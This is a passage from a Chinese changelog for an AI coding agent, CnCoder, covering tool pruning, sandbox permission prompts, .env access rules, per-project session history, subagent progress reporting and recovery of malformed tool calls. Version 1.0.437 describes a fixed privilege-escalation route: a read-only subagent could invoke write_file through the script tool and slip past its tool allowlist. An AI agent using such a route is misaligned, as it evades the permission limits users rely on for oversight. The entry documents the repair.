（定时器已随状态切换清除，该值自然静止、不再增长），让「已用 Ns」继续可见且
不再跳动。成功/失败仍优先用真实耗时，行为一致。

---

## [1.0.439] — 2026-10-07

### 工具卡片计时降噪 + 构建产物回收站守护

#### 一、只有超过 3 秒还未完成的工具调用才显示用时

此前每个工具卡片都会挂一个「已用 Ns」。但 3 秒内完成的调用占绝大多数
（读文件、列目录、grep…），给它们都标数字是纯噪音：占横向空间，且让眼睛在
快速滚动的对话里不断被数字勾住。真正需要计时的是那种卡住、让人怀疑是不是
死了的调用。

实现上不只是「显示时过滤」：未达阈值前根本不写 state（`ChatPanel.tsx` 的
`useElapsedSeconds`），因此短耗时工具完全不会触发每秒重渲染 —— 省掉的是
渲染开销，而不只是视觉噪音。冻结态同理，真实耗时不足 3 秒的一律不显示。

#### 二、内置工具精简：17 → 14（核心 11 + 按需 3）

判据（用户原则）：**操作系统自带命令能方便替代的能力，就不占内置工具位。**

据此移除 3 个后台命令管理工具 —— `check_command` / `list_background_commands` /
`kill_background_command`。它们原先能做而系统命令做不到的只有两件事，
本次已把缺口补齐，故不再必要：

| 原工具做的事 | 原先为什么必须内置 | v1.0.439 怎么解决 |
| --- | --- | --- |
| 查后台输出 | 输出只在内存缓冲，OS 读不到 | 输出同时落盘到 `.cncoder/background/bg-<id>.log`（该目录已被 gitignore），用 read_file 读 |
| 终止后台进程 | 拿不到 OS PID | 回执直接给出 PID；进程启动已 setsid 自成会话（pgid == pid），Unix 用 `kill -TERM -<pid>` 整组终止，Windows 用 `taskkill /PID <pid> /T` |
| 列全部后台命令 | 只有内部有登记表 | 启动时已知 PID，用 tasklist / ps 即可，无需专门工具 |

顺带修掉两个真实缺陷：

1. **后台输出超 1MB 会丢掉开头**（内存缓冲截断，只保留最新部分）。落盘后不再受限。
2. **两处提示指向不存在的工具** —— run_command 超时转后台的回执写着
   「使用 check_command 工具查询后续输出，或 kill_background_command 终止」。
   这类断链提示会引导模型反复调用一个不存在的工具（与 v1.0.437 修的是同一类问题）。
   已改为直接给出 PID 与日志路径。

另补一处：`list_background_commands` 原本**顺带**承担了「回收已结束进程」的职责，
移除后若不补，后台进程表会一直累积已退出的条目（持有 Child 句柄与输出缓冲）。
已在每次启动新后台命令时回收一次。

内部接口 `check_background_process` / `kill_background_process` /
`list_background_processes` 保留 —— cncoder-core 的后台看门狗（agent.rs）
仍在使用，「非法 ID 不得 panic、原因必须可判定」的测试也改为从内部接口进入。

**清单（v1.0.439 起）**

```
核心集 11（无条件注册，GUI / CLI / headless 都有）
  read_file  write_file  edit_file  search_files  list_directory
  run_command  read_tool_result  web_search  web_fetch  todo_write  script

会话集 2（register_session_tools，仅 GUI 注入了 SessionHistorySearcher）
  list_sessions  read_session_history

子代理 1（register_subagent_tools，仅 GUI 且已注入 SubagentManager）
  run_subagents_parallel
```

`write_file` 自 v0.1.0-alpha 起就在，从未新增、也从未与 `edit_file` 合并 ——
两者语义不同（整文件覆写 vs 按唯一锚点做局部替换），主流编码 Agent 均分开保留。
（`delete_file` / `move_file` 则是 v1.0.405 精简时**直接删除**的，不是合并进
write_file；按同一原则本次不恢复，删改走 run_command。）

数量演变：14（v0.1.0）→ 99（2026-09-11 失控）→ 13（v1.0.405 精简）→ 17 → **14（现在）**。

**新增清单护栏测试**（registry.rs）：把核心集 11 与 GUI 全开 14 分别钉死，
并断言会话工具不得进核心集（CLI 未接线，注册即必败）。目的不是禁止增删，
而是禁止**悄悄**增删 —— 历史上每次数量变化都没有显式确认，用户察觉时已经
「莫名多出好几个」。今后任何人改动数量都会让测试变红，必须先同步清单与理由。

#### 三、构建产物不再静默搬进回收站

构建脚本内的删除本来就走 `lib\Permanently.ps1`（.NET 删除，不经回收站）。
但构建链上的第三方程序（cargo 自身清理旧产物、npm/vite、NSIS）不受我们控制，
实测某些受管环境会把**任意**删除重定向到回收站 —— 此时磁盘一点没释放，
只是把垃圾搬了个地方（历史实测 6 天累计 262.63 GB / 523,675 条）。

因此加了两道措施：

1. `build.ps1` 在构建前后各采样一次回收站条目数，增量超 200 条即明确告警，
   提示用户真去清空 —— 把「静默搬垃圾」变成「看得见的告警」。只统计顶层
   条目（每删除一项 = 1 个 `$I` + 1 个 `$R`），不在数万条目上递归。
2. 新增 `scripts/Clear-RecycleBin.ps1`：用 .NET 直接删除 `$I`/`$R` 条目，
   真释放磁盘簇。支持 `-Drive E` 指定盘符、默认 dry-run、`-AllUsers` 才动
   其他账户的条目。自带 `Clear-RecycleBin` cmdlet 会弹确认框且无法只清单盘。

顺带清掉了 `integration_test_skill.ps1` / `publish_gitee.ps1` 里残留的
`Remove-Item`（虽然不在主构建路径上，但同样是「搬进回收站」的隐患）。

---

## [1.0.438] — 2026-10-06

### 沙箱外文件读写授权 + 对话历史按项目隔离

#### 一、沙箱外文件：读写一律不直接失败

用户诉求：「如果是沙箱外的文件，不管是读还是写，都不能直接失败，全权情况下要直接
允许，其它情况下则弹出权限请求。」

先确认了一件事：`write_file`（executor.rs:6813）与 `edit_file`（:6912）**都调同一个
`resolve_path`**，所以读写共用一道关卡 —— 改一处即同时覆盖读写，无需分别处理。

| 权限模式 | 沙箱外路径（读或写） |
| --- | --- |
| `full` | 直接放行（v1.0.437 已有） |
| 其它 | 返回 `PermissionDenied` → 弹权限对话框（本次） |

关键在于**返回哪种错误**：`PermissionDenied` 会被 Agent 的 `is_permission_denial`
捕获 → `pending_permission_denied` 入队 → 弹窗（不允许 / 本次允许 / 加入白名单）；
若返回普通 `ExecutionFailed`，对话框永远不弹（这正是 v1.0.437 修过的断链）。
用户批准后工具名进 `runtime_overrides`，重跑时走「已授权工具」分支，不再受限。

报错文案也重写为可行动形式：说明这是「沙箱外」而非「不允许」，并指引
「常规依赖建议用加入白名单并填入该路径，避免每次都要确认」。

另：`check_path_permission`（执行前预检查）同步给出可行动提示，让弹窗**提前**发生，
不白跑一次工具调用。

安全底线未动：路径遍历（`..`）与受保护文件检查在 full 下同样不放行。

#### 二、对话历史按项目隔离

用户诉求：「打开 A 项目时只加载 CnCoder 在 A 项目内工作时的聊天记录」——
指右上角回放按钮下方「对话历史」下拉；「新窗口 / 未打开项目 / 该项目下无对话」
则列表为空。

**根因：会话体系里根本没有「项目」这个概念。** `SessionMetadata` /
`SessionData` 均无项目字段，`sessions` 表也没有该列，GUI 的 `list_sessions`
直接调 `list()` 返回**全部**项目下的会话。

实现（自底向上）：

1. **数据层**：`SessionData` / `SessionMetadata` 新增 `project_root`（规范化的
   绝对路径）；`Session::new` 从执行器的 `working_dir` 取值，分支会话继承父会话。
2. **存储层**：`sessions` 表新增 `project_root` 列 + `idx_sessions_project` 索引；
   新增 `list_by_project()` 查询。
3. **迁移**：旧库（无该列）用 `PRAGMA table_info` 探测 + `ALTER TABLE` 补列。
   ⚠ **建表 → 迁移 → 建索引的顺序不可调换**：`CREATE TABLE IF NOT EXISTS` 在
   已存在的旧库上不会执行，随后的 `CREATE INDEX ON sessions(project_root)` 会
   引用不存在的列 → 整个 `execute_batch` 失败 → `open()` 返回 Err →
   **升级用户的应用启动即崩**。此缺陷由回归测试
   `migration_adds_project_root_column_to_legacy_db` 精确复现并已修复。
4. **规范化**：`normalize_project_root()` 统一「绝对路径 + 正斜杠 + 无尾分隔符 +
   Windows 转小写」，避免 `E:\proj` 与 `e:/proj/` 被当成两个项目。
5. **GUI**：`list_sessions` 改走 `list_by_project`；5 处会话落盘点
   （`persist_session_snapshot` 的调用方、增量保存、窗口关闭保存、分支）均写入
   项目标识。已有会话沿用其原项目（会话不应因切换项目而「搬家」）。

**隔离语义**：旧会话（无项目标识）**不出现在任何项目的历史里** —— 无法确认归属，
在任意项目展示都是噪声。分支会话继承父会话归属。

#### 三、附带修复：构建产物不再进回收站

用户反馈「每次构建都会在回收站增加很多文件」。取证 E 盘回收站一度 21 GB /
15,595 文件（本账户 5.9 GB 全是 `.o` / `.rlib` / `.temp-archive`）。

**根因不在项目脚本** —— `build.ps1` / `clean-build-cache.ps1` 都正确调用了
`lib/Permanently.ps1`（`[System.IO.Directory]::Delete`，绕过回收站）。
真凶是**直接执行 `cargo clean -p <crate>`**：cargo 自身的删除同样会被 Windows
Shell 判为「可恢复删除」而进回收站（本项目历史坑：6 天堆了 262 GB / 52 万条）。

新增 `scripts/CargoCleanPermanently.ps1`：效果等同 `cargo clean`，但走 .NET API
不经回收站，支持 `-Package` / `-Keep`。

#### 测试

core 1962 + tools 515 + GUI 337 全通过；新增 12 个测试。

其中迁移测试的价值最高 —— 它抓到的是「升级用户应用启动即崩」的真实缺陷。
沙箱外路径的 3 个测试刻意断言错误**类型**必须是 `PermissionDenied`
（而非笼统的「是错误就行」），因为类型决定了对话框会不会弹。

#### 顺带记录：沙箱内无法验证删除行为

在 WorkBuddy 沙箱中用 PowerShell 删文件会**静默失败**（报成功但文件仍在、
磁盘 0 MB 释放）。曾据此误判 `Permanently.ps1` 有 bug，实测才发现是沙箱拦截。
更需注意的是：用 `Remove-Item` 做删除实验时，那 500 MB 测试数据**进了回收站**，
需手工清除。⇒ 沙箱内做删除类实验要格外小心；验证「是否真释放」需对比
`shutil.disk_usage` 前后差值，且样本 ≥100 MB（<10 MB 会被文件系统缓存干扰）。

---

## [1.0.437] — 2026-10-06

### script 工具可用性、.env 访问、权限请求路径白名单

#### 一、script 工具：诊断结论是「已修好，但测试是假通过」

用户报告 script 失败。取证 `session_202610052101348290000.json`（10-05 22:58）
找到唯一一次失败：

```
自定义工具 'script' 未配置 command
```

根因是 `build_tool` 把分类填成了 `ToolCategory::Custom("script")`，而执行器的
自定义工具分支只认 `Custom(_)` 分类、随后必然取 `custom_command` —— 内置工具
没有它，于是**每次调用都 0ms 秒失败**。该缺陷自 `9082b57` 引入起就存在，
即「script 从未真正执行过」。v1.0.434 已修分类并加了回归测试。

但本轮追查发现两个**新问题**：

1. **原有测试是假通过**。`script_dispatches_to_builtin_host_not_custom_branch`
   只断言「错误信息不含『未配置 command』」—— 而「工具根本没注册」返回的
   `ToolNotFound` 同样满足该断言，测试照样绿。本次补
   `script_is_discoverable_and_runnable_in_production_registry`，
   在**生产注册表**上断言「已注册 + schema 可见 + 分类非 Custom + 执行成功」，
   才真正锁住这条链路。

2. **子代理无法使用 script**。`readonly_subagent_toolset()` 不含它，而
   `tools.grep_lines` 沙箱内流式扫描大文件恰恰是子代理最需要的省上下文手段
   （此前子代理面对大文件只能整篇 read_file 搬进上下文）。已加入只读工具集。

由此引出并修复一个**权限提升漏洞**：`is_tool_allowed` 原先只查全局注册表 +
`hidden_from_llm`，**不查**子代理的 `allowed_tools`。一旦把 script 放进只读
子代理的工具集，它就能 `tools.invoke("write_file", ...)` 越权写入，绕过子代理
隔离。修复：新增 `ToolContext.caller_tool_allowlist`，子代理执行 script 前写入
自身工具集，`is_tool_allowed` 改为「全局可见 **且** 在调用方白名单内」两道判据。

> 关于「为什么不给 script 合并进 run_command」：两者本质不同。`run_command`
> 起子进程跑 shell，省不了上下文；`script` 在沙箱内编排其他工具
> （`tools.invoke` / `tools.grep_lines` / `sink.text`），省的是 token ——
> 大文件在脚本内扫描，只把摘要回给模型。这个能力无法由 run_command 承载。

#### 二、完全访问模式下放开 .env

`.env` 在默认 `protected_files` 里，读取会被「访问受保护文件被拒绝」拦掉。
用户反馈「完全访问下不要限制对 .env 的访问，不然会经常导致读取失败」——
排查配置、核对环境变量是极常见的只读操作，被拦后模型只能反复重试或瞎猜。

原先受保护文件检查散落**三处**复制粘贴（`executor.rs` 的
`check_path_permission` 与 `resolve_path` 两个分支）。本次统一抽成
`is_protected_file_hit(permission_mode_full, protected_files, relative)`：

- `permission_mode == "full"` → 放行；
- `recommended` / `restricted` → **保持拦截**（安全策略的一部分，不动）；
- 路径遍历（`..`）与绝对路径越界是另一套检查，**全权下也不放开**。

`check_config_protection` 侧的写保护同步处理，但只放行 `.env` / `.env.local`：
`.git/*` 与 Agent 自身配置（`.mcp.json` / `settings.json`）**仍然保护** ——
那不是项目的 .env，误写代价完全不同。

#### 三、权限不足立即发起权限请求（原实现根本不会弹窗）

用户诉求：「读文件遇到权限不足，不能是读取失败，应立即发起权限请求」。追查发现
两个断链：

1. **OS 级权限不足根本没被归类**。所有文件 IO 错误一律走 `ToolError::ExecutionFailed`，
   而权限对话框只由 `ToolError::PermissionDenied` 触发 —— 所以对话框**永远不会弹**。
   修复：新增 `is_permission_denied_io` + `file_io_error`，read_file / write_file /
   edit_file 的 IO 错误在权限不足时改返回 `PermissionDenied`。
   判据用「kind == PermissionDenied **或** 文本含拒绝访问/Access is denied」，
   覆盖 Windows 上未被正确归类的本地化文案。

2. **全权模式下对所有拒绝都静默**。Agent 原本在 full 模式下一律不弹窗。
   但 full 只解除了**沙箱策略**，解不开**文件系统 ACL** —— 那种情况下模型无论
   重试还是换工具都不可能成功。修复：新增 `requires_user_grant` 判据，仅当
   拒绝原因属于 OS 级（带固定 marker）时才在 full 模式下仍弹窗；
   沙箱策略类继续静默，避免弹一堆无需决策的窗。

#### 四、白名单按路径授权（替代按工具名）

原「加入白名单」的实现粒度是**工具名** —— 放行 `read_file` 等于对该工具触及的
**所有**路径开绿灯，远超用户意图。用户明确要求专门处理。

- 新增 `ToolContext.path_allowlist` 与 `ApprovalDecision::ApprovedWithPath`；
- 匹配语义：完全相等 / `目录/**` 前缀 / `*.env` 后缀 / `**` 全放行；
- **边界安全**：无通配符时按路径分隔符边界比较，`E:/proj` 不得放行
  `E:/project-x/.env`。误放行比不放行危险得多。
- GUI 新增 `PermissionApprovalCard`：「加入白名单」展开路径输入框并预填从
  工具参数解析出的目标路径；留空确认则退回旧的工具名白名单（保留原行为）。
- 持久化到 `.cncoder/path_allowlist.json`，与 `trusted_tools.json` 分开存放，
  便于用户分别查看与撤销。

#### 测试

core 1959 + tools 511 全通过，新增 22 个（Rust 15 / 前端 7）。
其中子代理隔离的 3 个测试**刻意用生产注册表**（`ToolRegistry::default()`），
而非测试自建的空注册表 —— 否则「工具不存在」同样会让断言通过，测不出白名单
是否真的生效。

---

## [1.0.436] — 2026-10-06

### 子代理执行反馈缺失 / 秒数 / 误判中断 / 思考输出不可见（四项修复）

会话取证：`~/.cncoder/sessions/session_202610061650436880000.json`（16:50 之后的最新一轮）
共 365 个事件，其中**子代理相关事件为 0**；同轮 `app_2026-W41.log` 记录了子代理
推理超时与取消，但用户侧只看到「已中断」。

#### 问题一：子代理进度回调从未接线（隐性失效）

`SubagentProgress` / `SubagentStep` 两个事件在 v1.0.433 就已实现
（`agent.rs` 接线 → `subagent.rs` 派发 → Tauri 转发 → GUI 渲染），
但**实际从未产生过一条事件**。根因在接线方式：

```rust
// v1.0.433 旧代码
let mut owned_manager = Arc::clone(manager);
if let Some(owned) = Arc::get_mut(&mut owned_manager) {   // ← 恒为 None
    owned.set_progress_callback(...);
} else {
    warn!("子代理管理器被其它持有者共享，本次并行批次的进度事件未接线");
}
```

`Arc::get_mut` 仅在引用计数为 1 时返回 `Some`。而 GUI 在
`lib.rs:2449` 把 manager 存进全局 `state.subagent_manager` 并 `clone()`，
refcount 恒 > 1 ⇒ **`get_mut` 永远失败，回调永远装不上**。
这正是「之前提过要求、代码里也写了、但功能没实现」的原因。
该 `warn!` 是唯一线索，但日志级别为 ERROR，被静默丢弃。

修复：setter 改为 `&self` + 内部 `RwLock<Option<..>>`，任何持有者都能安装回调。
另补两处此前遗漏：

- `task` 单任务路径原先**完全没有**任何运行期反馈 → 同样接上两个回调；
- `execute_with_router` / `execute` 原先**不发完成事件**（`emit_progress` 只在
  批量收集循环里调用）→ 下沉到 `execute` 内部，成功/失败都发 1/1 事件。

批量路径 worker 内的 manager 显式置 `progress_callback: None`，
避免 worker 的 1/1 与收集循环的 k/N 双发（否则进度显示为 4/3 之类）。

#### 问题二：长耗时工具无耗时显示

新增 `useElapsedSeconds` hook：running 期间每秒递增，工具结束后按后端
`duration_ms` 冻结。`durationMs` 在实时（`appendEvents`）与重放
（`rebuildDisplayItemsFromEvents`）两条路径都回填。
hook 调用置于 `MessageItem` **组件顶层** —— 工具 JSX 位于条件分支内，
写在里面会违反 Hooks 规则。

#### 问题三：子代理被误判为「已中断」（根因与用户描述不同）

`ChatPanel.tsx` 有个兜底：`STALE_TOOL_MAX_AGE_MS = 150_000`，超 150s 即把
running 卡片标为 `interrupted`。而 `run_subagents_parallel` 实测耗时
**336783ms / 400735ms**，后端 `ToolCallFinished.success = true`（子代理全部跑完）。
即：**子代理并没有失败，是前端等不及自己判了死刑**，且因
`item.status === "running"` 才渲染明细，批次一结束明细就消失，
用户既看不到原因，也分不清是全部中断还是部分中断。

修复：

- 长耗时工具（`run_subagents_parallel` / `task`）豁免 150s 阈值，
  独立上限 1500s（后端批级墙钟 1200s + 收尾余量），普通工具行为不变；
- 子代理明细改为「只要有内容就展示」，工具完成后作为执行明细保留，
  并显式标注「N 成功 / M 失败」；
- `SubagentProgress` 改为**持久化**（每子代理一条、量级很小），
  重开会话后成败与原因不再消失；`SubagentStep` 仍不落盘（高频噪音）；
- 补齐重放路径对 `subagent_progress` 的消费；
- 失败 `detail` 改为优先透出 `SubagentResult.error` 全文首段
  （此前只取 `output` 首行，而失败时 `output` 为空 → 恒显示「未知原因」）。

#### 问题四：几乎没有思考输出

同一会话 71 次推理中 **56 次** `InferenceComplete.content` 为空，
而 `completion_tokens` 高达 677~1466 —— 模型确实输出了大量内容。
根因：`agent.rs` 流式循环只读 `choice.delta.thinking`，而 DeepSeek 系模型
（`dots3-note-prev` / `space-bunny-alpha`，经 Ecloud 等聚合平台）的推理走
`delta.reasoning_content`（原始 `reasoning` 字段由 serde `alias` 并入），
两者是**并列**字段，于是这类模型的思考被整体丢弃。

修复：新增 `extract_stream_thinking()` 同时读取两个来源
（`thinking` 优先，缺失时回落 `reasoning_content`）。

#### 测试

Rust 侧新增 10 个测试（96 个 subagent 测试全通过；1956 个 core 测试零回归），
前端新增 12 个（337 个全通过），其中 4 个为端到端场景复现：
子代理 3 个跑 400s 的完整事件流、400s 不被误判、思考不丢失、思考+正文并存。
新增测试均刻意在「存在额外 Arc 持有者」或「真实 336~400s 耗时」等
**生产条件下**构造——旧写法在独占 manager 的单元测试里是能通过的，
这正是原缺陷逃过全部测试的原因。

---

## [1.0.435] — 2026-10-06

### 1.任务「莫名其妙停止」：模型用文本吐工具调用，框架四个兜底解析器全部漏接

用户反馈在 CnCoder GUI 里跑「全面细致地检查本项目」的任务时，任务在中途无声停止：
界面停在一条助手消息上，没有报错、没有提示，也没有继续推进。

#### 现场取证

查 `~/.cncoder/sessions/session_202610052101348290000.json`（模型 `stealth/space-bunny-alpha`），
最后一段事件流：

```
User > InferenceStart > InferenceComplete > ToolCallStarted > ToolCallFinished
 > IterationProgress > InferenceStart > InferenceComplete > SessionStats > Done
```

最后一轮**没有 `ToolCallStarted`** —— 工具压根没被调用，但循环直接 `Done` 了。
`SessionStats.tool_call_count` 只有 1（仅 `read_file`），`Done.output` 里却塞着
一整段工具调用文本：

```
<function_calls>
<invoke name="run_subagents_parallel">
<parameter name="intent">并行检查前后端关键文件…</parameter>
<parameter=tasks>[{"description": …}, …]</parameter>
</function>
</tool_call>
```

注意这个形状是**畸形且未闭合**的：`<function_calls>` 有开标签无闭标签，
`<invoke>` 用 `</function>` 误闭合，参数还混用了 `<parameter=tasks>` 无引号写法。

#### 根因：解析器要求精确闭标签 + 失败静默 + 兜底判据够不着

失效链逐环都在 `agent.rs` 里核对过：

| # | 位置 | 失效点 |
| --- | --- | --- |
| 1 | `12885` | `recover_text_wrapped_tool_call` 被调用，意图是救回文本形式的工具调用 |
| 2 | `11997`/`12052`/`12111`/`12198` | 四个子解析器各自只认 `to=functions.`、`<tool_call>`、DSML、`<minimax:tool_call>`。其中 `parse_minimax_generic_format` 的 `let end_pos = text.find(end_marker)?`（原12203 行）是硬失败——缺 `</minimax:tool_call>` 就整函数 `None`，连它内部现成的 `<invoke name=` 正则（12218 行）都执行不到 |
| 3 | `11982` | `recovered.is_empty()` → **静默 `return 0`，一行日志都没有**。这是「莫名其妙」的直接来源：既没恢复，也没留痕 |
| 4 | `12495` | 仅剩的兜底 `looks_like_task_intent` 也够不着：内容 2030 字符 > 500 上限（14557 行），且开头是 `<` 不是「让我/I will」（14590 行） |
| 5 | `12509` | 落到 `StepClassification::Final` → `Done`，整段 XML 被当最终回复收尾 |

对照确认：`run_subagents_parallel` 工具**注册正常**（`registry.rs:888`，
GUI 入口 `librs:1220` 接线，执行路由 `agent.rs:17479`），只是从未被调用到。

横向扫全部历史会话的 310 次 `Done` 事件，只有这一例命中 —— 属孤立边缘 case，
但后果是任务链静默崩塌且零可观测性，故按协议层缺陷修复。

#### 修复：三层防线

1. **新增宽松泛型解析器** `parse_invoke_anchor_format`：不再依赖专用外层标记，
   改以 `<invoke name="X">` 为锚点。闭标签按`</invoke>` → `</function_calls>`
   → `</function>` → 下一个 `<invoke` 起点 → 文本末尾依次容错；参数同时接受
   `<parameter name="x">` 与 `<parameter=x>` 两种写法。
   > 实现细节：`parameter` 取值的正则必须加 `(?s)`。参数值常跨多行（JSON 数组、
   > 代码片段），Rust `regex` 的 `.` 默认不匹配换行，漏掉会静默解析出零参数
   > ——这个坑在本次开发中真实踩到过。

2. **解析失败不再静默**：原 `return 0` 前补`has_unparsed_tool_call_markers`
   诊断，命中工具标记却解析不出调用时打 `warn!` 并记录原文前缀，便于事后定位
   模型侧的协议漂移。

3. **分类器加安全网** `looks_like_tool_call_anchor`：即使兜底解析再度失手，
   只要正文里有高置信度工具调用锚点且 `tool_calls` 为空，就判`TextToolCall`
   走重试（已有 3 次上限 + Warning 事件），而不是把 XML 当最终回复收尾。
   > 该判据参与控制流，误报会白白触发重试并弹出误导性Warning。因此要求
   > 「带参数或闭标签」才算数——模型在讲解 XML 语法时通常只提一句开标签
   > （如"示例写着 `<invoke name="tool">`"），不应被判为要调工具。

#### 验证

新增 5 个回归测试，其中 `repro_malformed_function_calls_is_now_recovered`
直接内嵌真实事故样本（从会话文件原样提取）：

- 畸形 `<function_calls>` 被正确恢复为 `run_subagents_parallel`，
  `intent` 解析为字符串、`tasks` 解析为 4 元素数组，正文无残留标签
- 规范闭合形态、同一块内多个 `invoke` 均能正确解析且不互相吞并
- 普通中文回复不被改写；讲解/复盘 XML 的散文不被误判为工具调用

`cargo test -p cncoder-core --lib` 全量通过。

## [1.0.434] — 2026-10-05

### 1. 并行子代理「已中断」：不是免费模型随机抽风，是工具对限流零自适应

用户反馈 22:46 之后 `run_subagents_parallel` 出现「已中断」、几次调用成功率很低。
查 `~/.cncoder/sessions/session_202610052101348290000.json` 的事件流 + 应用日志，
完整时间线如下（本地时间）：

| 时间 | 事件 |
| --- | --- |
| 22:47:08 | 派 5 个 worker → 工具直接 reject「最多支持 4 个」（`dur=0ms`） |
| 22:47:23 | 派 4 个 worker，此后 **8 分钟无任何事件** |
| 22:52:24 | `子代理 [f6095082] 第 3 次推理超时（240s 无响应），已中断` |
| 22:53:31 | `子代理 [e2508764] 第 4 次推理超时（240s 无响应），已中断` |
| 22:54:49 | `子代理 [50819446] 已被取消` |
| 22:55:24 | 用户重发「继续完成任务」，整批作废 |
| 22:55:50 | 同样 4 个任务重派 → **140 秒成功** |

#### 根因：worker 推理超时硬编码 240s，且整批并发打同一个网关，没有任何退避

`subagent.rs` 里 `INFERENCE_TIMEOUT_SECS = 240` 是写死的：4 个 worker 同时打
provider，网关排队/限流 → 每次推理死等满 240s 才判死，3~4 轮就是 720~960s。
期间工具侧**既不做并发降档、也不告诉父代理该怎么办**，父代理只能干等后取消。
第二次重派能成，是因为网关压力已释放——同一份任务换个时机就好，说明不是模型能力问题。

顺带两个次要损耗：任务数超槽位时整条 reject（白丢一次工具调用 + 一轮迭代，
即 22:47:08 那次）；整批失败时错误里没有任何「降并发/分批」的提示。

#### 修复

1. **限流熔断（核心）**：新增 `note_inference_timeout` / `reset_inference_timeouts`，
   worker 推理超时即计入累计证据；`refresh_concurrency_from_perf_tier` 在
   `RATE_LIMIT_STREAK`(2) 次后把并发减半、持续限流则压到 1。批次干净跑完（无超时失败）
   才清零，避免偶发抖动被永久惩罚。
2. **可操作错误文案**：worker 超时错误改为
   「疑似 provider 限流或并发过高：请每批只派 N 个以内子代理（分批执行），或改用付费模型」。
3. **超额自动分批**：任务数 > 可用槽位时不再整条报错，自动切成
   `ceil(total/slots)` 批顺序跑完再合并（上限 `AUTO_SPLIT_MAX_BATCHES`=3 批，
   再多仍报错让模型自己拆，免得串行批数远超批墙钟）。

4. **`agent.rs` 预检同步放宽（否则自动分批永远走不到）**：此前 `execute_subagents_parallel_tool`
   里有道**更早**的 `task_count > max_tasks` 预检，会先把超额任务用 `InvalidArguments` 秒拒，
   导致子代理层的自动分批根本执行不到（22:47:08 那次 5 个任务就死在这里）。现改为
   「可用槽位全满 / 批数超 3 批」才拒绝，其余放行交给子代理层分批，并抽出纯函数
   `plan_subagent_batches` 便于守门；顺带把两处面向模型的提示文案从「超出须分批」
   改成「超出会自动分批，不必自己拆成多次调用」，减少被秒拒后重试浪费的一轮迭代。

守门测试 9 条（熔断降档 / 持续限流压到 1 / 证据清零 / 自动分批 / 超上限仍报错 /
顺序与产出保真 / 预检三态：槽位全满拒绝、容量内放行、超额放行且超 3 批拒绝），
三次变异验证（熔断下限、恢复老 reject 行为、去掉分批）均正确变红。

### 2. `script` 工具从未真正跑通过：每次调用都秒失败「未配置 command」

22:58:50 现场：模型调用 `script`（带 `intent` + `code`，code 里是
`tools.grep_lines` / `tools.invoke("read_file", ...)`），`duration_ms=0` 直接失败：
`工具执行失败 [script]: 自定义工具 'script' 未配置 command`。

#### 根因：内置工具被注册成了 `Custom` 分类，被「自定义工具」分支吃掉

`script` 的执行逻辑在内置分发里（`"script" => host::execute_script`），
但 `build_tool()` 把分类填成了 `ToolCategory::Custom("script")`。
执行器的分流判据是 `matches!(tool.category, ToolCategory::Custom(_))`
——不看有没有 command、只看分类——进分支后第一件事就是取 `custom_command`，
内置工具没有这个字段，于是**每次调用 0ms 秒失败**。
即 `script` 自 9082b57 引入起从未真正执行过一次。

#### 修复（两层）

1. **改根因**：`script` 归类改为 `ToolCategory::Command`（执行语义）。
2. **加防御**：自定义工具分支的判据补上 `tool.custom_command.is_some()`。
   真正的自定义工具一律经 `register_custom_tools` 注册并 `with_custom_command(..)`，
   `custom_command` 恒为 `Some`，故不会误伤；而「Custom 分类 + 没有 command」
   只可能是内置工具被误标 —— 放行给内置分发，并 `warn!` 留诊断线索。

守门测试 2 条（分类不得为 Custom / 经真实 executor 分发不得再出现「未配置 command」），
两次变异验证（恢复错误分类 → 分类用例红；同时撤掉执行器防御 → 复现生产错误原文）均正确变红。

### 3. 手动停止任务：删掉编造的「进度报告」，只留一行提示

`stop_inference` 原先会拼一段结构化收尾卡片：任务步骤 ✅/⬜ 列表、工具调用次数、
「中断原因」「执行情况」「您可以在新对话中继续执行剩余任务」。
步骤进度在任务步骤条里已实时展示过，工具次数对后续决策无价值，
「请在别处继续」属未经请求的指导 —— 对齐主流 harness（Claude Code / Codex / Aider）
「停下 + 一行提示」的做法，精简为 `⚠ 任务已被您主动中断`。

**保留**的部分都是机制而非仪式：取消令牌 + abort、清理审批/输入通道（防泄漏）、
保存会话快照（否则已产生的消息丢失）、`done` 事件（否则界面永久转圈），
以及 `<interrupt-start>` 标记（前端靠它把本轮判为「中断」而非「正常完成」，
去掉会被 done 补一个 `<summary-start>` 把中断轮误判为已完成）。

## [1.0.433] — 2026-10-05

### 1. `edit_file` 反复失败：报错只说「0 处匹配」，模型无从自查

用户反馈在 v1.0.431 上某个任务里 `edit_file` 连续 7 次全失败，最后被
「相同参数重复调用 3 次」的 Doom Loop 拦截。**工具本身没坏**——匹配的 3 档
（逐字精确 / EOL 容错 / 整行 trim 容错）确实都命中 0 处，真正的问题在报错信息。

#### 根因：上下文压缩后模型重建的 `old_str` 逐字失真，旧报错不含定位线索

真实事故文件 `frontend/lib/screens/register_screen.dart`：第 70 行是
`    } finally {`（带缩进），第 53 行是 `    } catch (e, stackTrace) {`。
压缩上下文后模型重建的 `old_str` 变成 `} finally {`（丢缩进）和 `} catch (e)`（漏
`stackTrace`），首行就对不上 → 三档全落空。旧错误只输出一句
「未找到 old_str（0 处匹配）」，模型既不知道**文件里真实的行号与内容**，也不知道
自己写的哪一行不一致，只能盲试重试 → 撞 Doom Loop。

#### 修复：`nearest_mismatch_hint`——用锚点偏移投票定位「最接近位置」并列出差异行

1. 对每对「`old_str` 第 j 行 ≡ 文件第 i 行（trim 后相等）」给偏移 `d = i + shift - j`
   投票，取票最多的 `d` 反推窗口起点（朴素滑窗会偏 1 行，锚点投票稳定命中）；
2. 输出**真实文件行号 + 带行号预览**（≤20 行，超出提示省略）；
3. 输出**不一致行对照**（最多 5 组：`old_str 第 j 行 … ≠ 文件第 i 行 …`），
   例如明确告诉模型「7 行 trim 后逐字一致，但你写的是 `} finally {`，文件里是
   `    } finally {`」；
4. 零锚点命中时**不编造**，直接返回空（不加噪音）。

模型拿到真实行号与差异，一次即可自查修正，不必盲试。

#### 验证

| 项 | 结果 |
| --- | --- |
| 新增 `crates/cncoder-tools/tests/edit_mismatch_diagnosis.rs` | 5 passed（复刻 CRLF Dart 事故 / 单行差异 / 完全无关 / 零锚点不编造 / 边界输入） |
| 变异验证（提示函数退回空串） | `reports_nearest_and_diff`、`single_line_diff` 正确变红，还原后 5 passed |

### 2. 并行子代理运行过程不可见：整批结束前不发任何事件

`run_subagents_parallel` 此前只在批次开始/结束各发一次事件，GUI 上就是一张长时间
「运行中...」的静态卡片。后端其实早有 `progress_callback` / `step_callback`（仅测试用、
未接线），本版把它们接进事件流：

- 新增 `SubagentProgress`（某子代理跑完：成败 + 全批完成数 + 结论首行 120 字）
